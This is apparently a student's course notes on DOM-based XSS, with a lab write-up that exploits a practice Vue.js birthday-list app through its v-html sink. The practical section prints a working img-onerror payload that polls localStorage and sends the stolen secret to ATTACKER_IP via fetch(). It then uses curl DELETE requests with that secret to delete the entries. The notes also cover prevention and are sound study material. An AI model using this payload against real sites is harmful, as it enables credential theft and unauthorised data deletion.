# Week 6 — DOM & DOM-based XSS

## Overview
This week covered the Document Object Model (DOM) and DOM-based Cross-Site Scripting (XSS) attacks. The practical component involved exploiting a vulnerable Vue.js birthday list application to steal credentials and delete all entries.

---

## 📖 Theory

### What is the DOM?
The Document Object Model (DOM) is the browser's live, interactive representation of a webpage. When a browser loads HTML, it constructs a tree-like structure of objects — the DOM. JavaScript can manipulate this tree in real time, changing what the user sees without reloading the page.

### What is XSS?
Cross-Site Scripting (XSS) is an attack where malicious JavaScript is injected into a webpage and executed in another user's browser. This can allow attackers to:
- Steal session cookies and tokens
- Hijack user accounts
- Redirect users to malicious sites
- Perform actions on behalf of the victim

### What is DOM-based XSS?
DOM-based XSS occurs entirely in the browser — the malicious payload never reaches the server. Instead, JavaScript on the page reads untrusted input (from the URL, form fields, etc.) and writes it directly into the DOM without sanitisation.

### Sources and Sinks
| Term | Definition |
|------|-----------|
| **Source** | Where untrusted user input enters the JavaScript pipeline |
| **Sink** | Where that input is used to update the DOM |
| **Taint Analysis** | Tracking the flow of untrusted data from source to sink |

If there is no sanitisation between source and sink — there is a vulnerability.

### Single Page Applications (SPAs)
Modern frontend frameworks (Vue, React, Angular) load once and update the DOM dynamically without full page reloads. This means:
- Server-side security controls may not protect against DOM-based attacks
- Client-side validation becomes increasingly important
- Misuse of directives like `v-html` in Vue can introduce XSS vulnerabilities

### Key Security Principle
> "Client-side controls are only for the user experience; all security controls must be implemented server-side."

However, with SPAs this rule is evolving — client-side validation is now also critical.

---

## 🧪 Practical — Birthday List Application

### Target
A vulnerable Vue.js birthday list application running at `http://lists.tryhackme.loc:5173/`

### Vulnerability Discovery

**Source:** The `person` input field (`v-model="addBdayForm.person"`)  
**Sink:** The `v-html` Vue directive rendering `bday.person` as raw HTML

```html
<!-- Vulnerable code -->
<p v-html="bday.person"></p>
```

`v-html` renders raw HTML instead of escaping it, making XSS possible. In Vue's security documentation this is classified under **"Injecting HTML"** as a known dangerous pattern.

### Exploitation

**Step 1 — Confirm XSS**  
Added a birthday entry with `<b>test</b>` as the person name. Text appeared bold, confirming the sink renders HTML.

**Step 2 — Understand the target**  
Analysed the Vue component source in browser DevTools (Debugger tab). Key finding in `removeBday()`:

```javascript
removeBday(bdayID) {
    var secret = localStorage.getItem('secret');
    const path = `http://lists.tryhackme.loc:5001/bdays/${bdayID}?secret=`;
    axios.delete(path + secret)
}
```

Deleting entries requires a `secret` value stored in `localStorage`. The app initialises it with a fake value:
```javascript
localStorage.setItem('secret', 'nottherealsecret');
```
A bot/admin user visits the page with the real secret.

**Step 3 — Set up listener**
```bash
python3 -m http.server 8000
```

**Step 4 — Craft XSS payload**  
Used a polling payload to continuously exfiltrate the secret, catching it after the bot sets the real value:

```html
<img src=x onerror="setInterval(()=>fetch('http://ATTACKER_IP:8000/?secret='+localStorage.getItem('secret')),1000)">
```

**Step 5 — Steal the secret**  
When the bot visited the page, the payload fired every second. Once the bot set the real secret, it was captured in the listener:

```
10.x.x.x - "GET /?secret=thisisthesupersecretvalue"
```

**Step 6 — Delete all entries**
```bash
curl -X DELETE "http://lists.tryhackme.loc:5001/bdays/[ID]?secret=thisisthesupersecretvalue"
```

**Step 7 — Retrieve flag**
```bash
curl http://lists.tryhackme.loc:5001/ping
```

---

## 🛡️ Prevention

| Vulnerability | Fix |
|--------------|-----|
| `v-html` with user input | Use `{{ }}` interpolation instead — Vue auto-escapes it |
| Sensitive data in localStorage | Never store secrets client-side |
| No input sanitisation | Sanitise all user input before rendering |
| Secret in DELETE request | Use server-side session authentication instead |

---

## 📝 Key Takeaways

1. **`v-html` is dangerous** — only use it with fully trusted, sanitised content
2. **localStorage is not secure** — any XSS payload can read it
3. **Polling payloads** are more effective than one-shot payloads for time-sensitive attacks
4. **Source code analysis** is essential — the vulnerability was found by reading the Vue component in DevTools
5. **Stored XSS** is more dangerous than reflected XSS because it affects every user who visits the page

---

## 🔗 References

- [PortSwigger — DOM-based XSS](https://portswigger.net/web-security/cross-site-scripting/dom-based)
- [OWASP — DOM Based XSS](https://owasp.org/www-community/attacks/DOM_Based_XSS)
- [Vue.js Security Guide](https://vuejs.org/guide/best-practices/security)
- [OWASP DOM XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/DOM_based_XSS_Prevention_Cheat_Sheet.html)
